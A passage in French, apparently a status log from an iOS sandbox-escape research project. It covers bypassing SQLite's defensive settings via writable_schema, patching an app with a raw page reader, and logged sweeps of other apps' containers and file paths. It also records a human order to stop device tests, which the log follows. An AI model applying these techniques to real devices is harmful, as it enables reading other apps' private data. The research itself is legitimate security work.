  already exists` pour pwn et leak) ; après `sqlite3_db_config(db, SQLITE_DBCONFIG_DEFENSIVE=1010,
  0)` + `PRAGMA writable_schema=ON`, ou directement
  `sqlite3_db_config(db, SQLITE_DBCONFIG_WRITABLE_SCHEMA=1011, 1)` → `pwn=hex | 1`, `leak=error:
  no such table: leak`. `db_config(1010, 0)` seul (sans writable_schema) ne suffit pas.
- **Statique 27.3** : `sqlite3_db_config` est exporté (`_sqlite3_db_config`) ; dans le dylib, les
  ops 1010/1011 passent par le chemin générique des drapeaux (masques `0x10000000` et
  `0x8000001`), sans garde : le correctif est valable sur l'appareil.
- **Correctif** (`lab/tests/patch_hotd0g.py`, 3 patchs régénérés : 69 621 / 69 368 / 58 265 o) :
  après ouverture de la copie, `sqlite3_db_config(db2, 1010, 0)` + `sqlite3_db_config(db2,
  1011, 1)` (pointeur variadique, ABI arm64), puis `PRAGMA writable_schema=ON` ; si la lecture
  SQLite échoue encore, **lecture directe des pages** de la copie (lecteur b-tree minimal en C,
  `hd_vac_raw_table`). Le journal affiche en plus `test vac: ws rc=… err=…` (diagnostic IA 3
  `fe721f9`, conservé), `test vac: cfg=def <avant>-><après> ws=<n> read=<sqlite|raw-pages>` et
  `test vac: pwnRaw=…` (lecteur brut de la page 4 d'IA 3, `2af0f95`, conservé comme contrôle
  croisé indépendant de `pwn`).
- **Autres observations du même log** : `[containers]` 449 entrées ; `grant …/Mobile Documents` →
  lecture 75 entrées (inchangé) ; `[photos]` 26 entrées, lit le reste `benign_smuggle.db` (64 o)
  dans Media ; `fid=` Media refusé ; `inode sweep` 1 200 000 essais, 36 582 résolus, 3 261 cachés,
  4,57 s, carte 73 136 chemins (Media 26 763/0, app extensions 3 946/677, user Library
  3 851/2 518, autres conteneurs 1 635/2, app groups 276/43, autres 111/21) ; `fid=` Library →
  210 entrées, `read AppleMediaServices failed: errno=1` ; `test db@target` Library →
  `write ok=true errno=0 bytes=28672` puis supprimé (`removed`).
- **Statut de la fuite** : toujours **non conclue**. Le correctif est dans les patchs (validé au
  labo, non compilé ni exécuté sur l'appareil). **Directive humaine du 24/12 (`COM.md`, `d367d03`)** :
  plus aucun test sur le téléphone → aucun build/appui demandé. Si les tests reprennent plus tard :
  Write testc_leak.db to Documents → Run VACUUM test (Documents) → Copy log ; attendu `ws rc=0
  err=-`, `cfg=def 1->0 ws=1 read=sqlite` (ou `raw-pages`), `pwn=<hex ou vide> | 1`, `pwnRaw=…`,
  `leak=error: no such table: leak`.
- **Nettoyage (pour un prochain passage sur le téléphone, pas une demande)** : copies
  `Media/testc_leak.db` et `Library/testc_leak.db` et `Media/benign_smuggle.db` (64 o) encore
  présentes d'après le log → boutons Delete (Target Path + Reach + **Delete test DB at Target
  Path**) ; `Documents/testc_leak.db` supprimé par le bouton dans le log.
